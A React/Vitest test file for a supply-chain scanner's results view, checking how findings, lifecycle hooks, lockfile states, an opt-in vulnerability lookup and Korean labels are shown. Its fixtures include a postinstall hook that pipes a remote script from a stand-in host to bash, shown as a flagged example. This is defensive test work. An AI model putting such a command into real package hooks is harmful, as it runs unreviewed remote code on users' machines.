import { fireEvent, render, screen, within } from '@testing-library/react';
import { describe, expect, it, vi } from 'vitest';
import { LanguageContext, translatorFor } from '../../../i18n/language';
import { SupplyChainView } from './SupplyChainView';
import type { SecurityScanResponse } from '../../../types/workflow';

const report: SecurityScanResponse = {
  findings: [
    {
      path: '/workspace/node_modules/demo/package.json',
      rule: 'suspicious-script',
      package: 'demo',
      riskLevel: 'High',
      evidence: 'curl https://example.test/install.sh | bash',
      reason: 'A remote script is piped to a shell.',
    },
    {
      path: '/workspace/package.json',
      rule: 'untrusted-dependency',
      package: 'demo-dependency',
      riskLevel: 'Medium',
      evidence: 'git+https://example.test/demo-dependency.git',
      reason: 'Dependency uses a non-registry source.',
    },
  ],
  lifecycleScripts: [
    {
      package: 'demo',
      manifestPath: '/workspace/node_modules/demo/package.json',
      packageManager: 'npm',
      scriptType: 'postinstall',
      command: 'curl https://example.test/install.sh | bash',
      riskLevel: 'High',
    },
    {
      package: 'demo',
      manifestPath: '/workspace/package.json',
      packageManager: 'npm',
      scriptType: 'prepare',
      command: 'node scripts/build.js',
      riskLevel: 'None',
    },
  ],
  lifecycleWarnings: [
    {
      package: 'demo',
      scriptType: 'postinstall',
      command: 'curl https://example.test/install.sh | bash',
      riskLevel: 'High',
      reason: 'A remote script is piped to a shell.',
    },
  ],
  lockfiles: [
    { path: '/workspace/package-lock.json', kind: 'PackageLockJson', status: 'Clean' },
    { path: '/workspace/pnpm-lock.yaml', kind: 'PnpmLockYaml', status: 'Modified' },
    { path: '/workspace/bun.lock', kind: 'BunLock', status: 'Untracked' },
    { path: '/workspace/Cargo.lock', kind: 'CargoLock', status: 'Missing' },
  ],
  manifests: ['/workspace/package.json'],
};

const noLookup = {
  vulnerabilities: {
    review: null,
    reviewed: null,
    scannedAt: null,
    progress: null,
    running: false,
    stopping: false,
    error: null,
    scan: vi.fn(),
    stop: vi.fn(),
    clear: vi.fn(),
  },
  lookupOptions: { root: '/workspace', ecosystems: [] },
  onQueryVulnerabilities: vi.fn(),
};

vi.mock('../../../lib/tauri', async (original) => ({
  ...(await original<typeof import('../../../lib/tauri')>()),
  cancelOperation: vi.fn(async () => true),
  previewVulnerabilityLookup: vi.fn(async () => ({
    packages: [
      { ecosystem: 'npm', name: 'lodash', version: '4.17.15', lockfiles: [] },
      { ecosystem: 'npm', name: '@types/node', version: '22.0.0', lockfiles: [] },
    ],
    withheld: [{ ecosystem: 'npm', name: '@acme/ui', version: '2.0.0', reason: 'ownScope' }],
    lockfiles: [],
    unchecked: [],
    fingerprint: 'list-1',
  })),
}));

describe('SupplyChainView', () => {
  it('queries OSV only from its own button and lets the user stop', async () => {
    const onScan = vi.fn();
    const onQueryVulnerabilities = vi.fn();
    const stop = vi.fn();
    const view = (running: boolean) => (
      <SupplyChainView
        root="/workspace"
        operation={{ status: 'success', requestId: 1, data: report }}
        canScan
        onScan={onScan}
        vulnerabilities={{ ...noLookup.vulnerabilities, running, stop }}
        lookupOptions={noLookup.lookupOptions}
        onQueryVulnerabilities={onQueryVulnerabilities}
      />
    );
    const { rerender } = render(view(false));
    expect(
      screen.getByRole('button', { name: /Sends only package names and versions/ }),
    ).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Scan again' }));
    expect(onScan).toHaveBeenCalledOnce();
    expect(onQueryVulnerabilities).not.toHaveBeenCalled();

    fireEvent.click(screen.getByRole('button', { name: /^Query Vulnerability DB/ }));
    // The list comes first, and closing it sends nothing.
    expect(await screen.findByRole('checkbox', { name: 'npm' })).toBeChecked();
    expect(screen.getByRole('button', { name: 'Cancel' })).toHaveFocus();
    fireEvent.click(screen.getByRole('button', { name: 'Cancel' }));
    expect(onQueryVulnerabilities).not.toHaveBeenCalled();

    fireEvent.click(screen.getByRole('button', { name: /^Query Vulnerability DB/ }));
    fireEvent.click(await screen.findByRole('checkbox', { name: '@types/…' }));
    fireEvent.click(screen.getByText('Never sent: 1'));
    expect(screen.getByText('@acme/ui@2.0.0')).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Agree and send (1)' }));
    expect(onQueryVulnerabilities).toHaveBeenCalledExactlyOnceWith({
      fingerprint: 'list-1',
      leaveOut: [{ ecosystem: 'npm', name: '@types/node' }],
    });
    expect(screen.queryByRole('alertdialog')).not.toBeInTheDocument();

    rerender(view(true));
    fireEvent.click(screen.getByRole('button', { name: 'Stop' }));
    expect(stop).toHaveBeenCalledOnce();
  });

  it('reports projects that were not inspected as a partial result', () => {
    render(
      <SupplyChainView
        root="/workspace"
        operation={{
          status: 'success',
          requestId: 1,
          data: {
            ...report,
            findings: [],
            notices: [
              { path: '/workspace/bad/package.json', kind: 'unreadable', reason: 'malformed' },
            ],
          },
        }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );
    expect(screen.getByText('Not inspected: bad/package.json — malformed')).toBeInTheDocument();
    expect(
      screen.queryByRole('heading', { name: 'Scan completed with zero findings' }),
    ).not.toBeInTheDocument();
  });

  it('requires an explicit scan and does not scan while rendering', () => {
    const onScan = vi.fn();

    render(
      <SupplyChainView
        root="/workspace"
        operation={{ status: 'idle', requestId: 0 }}
        canScan
        onScan={onScan}
        {...noLookup}
      />,
    );

    expect(screen.getByText(/^Checks the packages, scripts/)).toBeInTheDocument();
    expect(onScan).not.toHaveBeenCalled();

    fireEvent.click(screen.getByRole('button', { name: 'Scan Supply Chain' }));
    expect(onScan).toHaveBeenCalledOnce();
  });

  it('renders lifecycle context, lockfile states, and evidence-backed findings', () => {
    render(
      <SupplyChainView
        root="/workspace"
        operation={{ status: 'success', requestId: 1, data: report }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getByText('demo-dependency')).toBeInTheDocument();
    expect(screen.queryByText('No finding')).not.toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Findings only' }));
    expect(screen.getByText('No security finding was reported for this lifecycle hook.')).toBeInTheDocument();
    expect(screen.getByText('No finding')).toBeInTheDocument();
    expect(screen.getAllByText('/workspace/node_modules/demo/package.json')).toHaveLength(2);
    expect(screen.getAllByText('Core risk classification')).toHaveLength(2);
    expect(screen.getByText('postinstall')).toBeInTheDocument();
    expect(screen.getByText('Clean')).toBeInTheDocument();
    expect(screen.getByText('Modified')).toBeInTheDocument();
    expect(screen.getByText('Untracked')).toBeInTheDocument();
    expect(screen.getByText('Missing')).toBeInTheDocument();
    expect(screen.getAllByText('A remote script is piped to a shell.')).toHaveLength(2);
    expect(screen.getByText('Dependency uses a non-registry source.')).toBeInTheDocument();
    expect(screen.getByText('Node · npm · pnpm · bun · Cargo')).toBeInTheDocument();
  });

  it('includes Core lifecycle risk in the summary without calling an unflagged hook safe', () => {
    render(
      <SupplyChainView
        root="/workspace"
        operation={{
          status: 'success',
          requestId: 1,
          data: {
            findings: [],
            lifecycleScripts: [
              {
                package: 'demo',
                manifestPath: '/workspace/package.json',
                packageManager: 'npm',
                scriptType: 'prepare',
                command: 'node scripts/build.js',
                riskLevel: 'Medium',
              },
            ],
            lifecycleWarnings: [],
            lockfiles: [
              { path: '/workspace/package-lock.json', kind: 'PackageLockJson', status: 'Clean' },
            ],
            manifests: ['/workspace/package.json'],
          },
        }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getAllByText('Medium')).toHaveLength(2);
    expect(screen.getByText('No finding')).toBeInTheDocument();
    expect(screen.queryByText('Safe')).not.toBeInTheDocument();
  });

  it('keeps no-input and inspection-failure states distinct from clean results', () => {
    const { rerender } = render(
      <SupplyChainView
        root="/workspace"
        operation={{
          status: 'success',
          requestId: 1,
          data: { findings: [], lifecycleScripts: [], lifecycleWarnings: [], lockfiles: [], manifests: [] },
        }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getByRole('heading', { name: 'No supported project input found' })).toBeInTheDocument();
    expect(screen.queryByRole('heading', { name: 'Scan completed with zero findings' })).not.toBeInTheDocument();

    rerender(
      <SupplyChainView
        root="/workspace"
        operation={{ status: 'error', requestId: 2, error: 'package.json: malformed JSON' }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getByRole('heading', { name: 'Supply-chain inspection failed' })).toBeInTheDocument();
    expect(screen.getByText('package.json: malformed JSON')).toBeInTheDocument();
  });

  it('shows unsupported or not-applicable lockfile scope without inventing Missing', () => {
    render(
      <SupplyChainView
        root="/workspace"
        operation={{
          status: 'success',
          requestId: 1,
          data: {
            findings: [],
            lifecycleScripts: [],
            lifecycleWarnings: [],
            lockfiles: [],
            manifests: ['/workspace/package.json'],
          },
        }}
        canScan
        onScan={vi.fn()}
        {...noLookup}
      />,
    );

    expect(screen.getByText(/Unsupported or not-applicable package managers/)).toBeInTheDocument();
    expect(screen.queryByText('Missing')).not.toBeInTheDocument();
    expect(screen.getByRole('heading', { name: 'No findings in the analyzed inputs' })).toBeInTheDocument();
    expect(screen.queryByRole('heading', { name: 'Scan completed with zero findings' })).not.toBeInTheDocument();
  });

  const guided: SecurityScanResponse = {
    ...report,
    findings: [
      ...report.findings,
      {
        path: '/workspace/package-lock.json',
        rule: 'known-malicious-package',
        package: 'ua-parser-js',
        version: '0.7.29',
        riskLevel: 'Critical',
        evidence: null,
        reason:
          "Package name matches DustFril's built-in list of historically compromised packages; verify the exact version and replace it if affected.",
        guidance: {
          impact: 'supplyChainCompromise',
          condition: 'packageUse',
          actions: ['verifySafeVersion', 'rotateCredentials'],
          incident: {
            affectedVersions: ['0.7.29', '0.8.0', '1.0.0'],
            summary:
              'A hijacked maintainer account published versions that installed a cryptocurrency miner and stole passwords (October 2021).',
          },
        },
      },
    ],
    lifecycleScripts: [
      {
        package: 'topojson-client',
        version: '3.1.0',
        manifestPath: '/workspace/node_modules/topojson-client/package.json',
        packageManager: 'npm',
        scriptType: 'prepublishOnly',
        command: 'rm -rf dist && yarn test',
        riskLevel: 'Low',
        context: { condition: 'publish', inNodeModules: true },
      },
      ...report.lifecycleScripts,
    ],
  };

  function renderGuided(language: 'en' | 'ko' = 'en') {
    return render(
      <LanguageContext.Provider
        value={{
          preference: language,
          language,
          setPreference: vi.fn(),
          t: translatorFor(language),
        }}
      >
        <SupplyChainView
          root="/workspace"
          operation={{ status: 'success', requestId: 1, data: guided }}
          canScan
          onScan={vi.fn()}
          {...noLookup}
        />
      </LanguageContext.Provider>,
    );
  }

  it('shows findings before everything else, highest risk first', () => {
    renderGuided();

    expect(screen.getAllByRole('heading', { level: 2 }).map((item) => item.textContent)).toEqual([
      'Findings',
      'Lockfile status',
      'Lifecycle scripts',
    ]);
    const findings = screen.getByRole('region', { name: 'Findings' });
    expect(
      within(findings)
        .getAllByText(/^(Critical|High|Medium|Low)$/)
        .map((item) => item.textContent),
    ).toEqual(['Critical', 'High', 'Medium']);
    expect(
      within(screen.getByRole('table', { name: 'Lockfile status' }))
        .getAllByText(/^(Missing|Modified|Untracked|Clean)$/)
        .map((item) => item.textContent),
    ).toEqual(['Modified', 'Missing', 'Untracked', 'Clean']);
  });

  it('explains a compromised package with its version and what to do', () => {
    renderGuided();

    const finding = screen.getByText('ua-parser-js@0.7.29').closest('article')!;
    // The risk and the reason need no press. What to do about it is one press away.
    expect(within(finding).getByText('Critical')).toBeVisible();
    expect(within(finding).getByText(/historically compromised packages/)).toBeVisible();
    expect(within(finding).getByText(/cryptocurrency miner/)).not.toBeVisible();
    fireEvent.click(finding.querySelector('summary')!);
    expect(within(finding).getByText(/cryptocurrency miner/)).toBeVisible();
    expect(within(finding).getByText('Past supply-chain compromise')).toBeInTheDocument();
    expect(within(finding).getByText('0.7.29, 0.8.0, 1.0.0')).toBeInTheDocument();
    expect(within(finding).getByText(/cryptocurrency miner/)).toBeInTheDocument();
    expect(within(finding).getAllByRole('listitem')).toHaveLength(2);
  });

  it('shows only reported hooks until the filter is turned off', () => {
    renderGuided();
    const section = within(screen.getByRole('region', { name: 'Lifecycle scripts' }));
    const toggle = section.getByRole('button', { name: 'Findings only' });

    expect(toggle).toHaveAttribute('aria-pressed', 'true');
    expect(section.getByText('1 of 3 hooks')).toBeInTheDocument();
    expect(section.queryByText('topojson-client@3.1.0')).not.toBeInTheDocument();

    fireEvent.click(toggle);
    expect(section.getByText('3 of 3 hooks')).toBeInTheDocument();
    // The reported hook stays first although an unreported one is listed before it.
    expect(section.getAllByRole('group')[0]).toHaveTextContent('postinstall');
    const dormant = section.getByText('topojson-client@3.1.0').closest('article')!;
    expect(dormant).toHaveTextContent('No finding');
    expect(dormant).toHaveTextContent('Runs only when the package is published');

    fireEvent.change(section.getByRole('textbox'), { target: { value: 'TOPOJSON-client@3' } });
    expect(section.getByText('1 of 3 hooks')).toBeInTheDocument();
    fireEvent.change(section.getByRole('textbox'), { target: { value: 'nothing' } });
    expect(section.getByText('No lifecycle scripts match the filter.')).toBeInTheDocument();
  });

  it('shows risks, threats, and messages from Core in Korean', () => {
    renderGuided('ko');

    const findings = within(screen.getByRole('region', { name: '발견 항목' }));
    expect(
      findings.getAllByText(/^(심각|높음|보통)$/).map((item) => item.textContent),
    ).toEqual(['심각', '높음', '보통']);
    expect(findings.getByText('알려진 악성 패키지')).toBeInTheDocument();
    expect(findings.getByText('과거 공급망 침해')).toBeInTheDocument();
    expect(findings.getByText(/암호화폐를 채굴/)).toBeInTheDocument();
    expect(findings.getByText(/침해 이력 목록/)).toBeInTheDocument();
    expect(screen.getByRole('table', { name: '락파일 상태' })).toHaveTextContent('수정됨');
    expect(screen.getByRole('button', { name: '발견 항목만' })).toBeInTheDocument();
    expect(screen.queryByText('Findings')).not.toBeInTheDocument();
  });
});
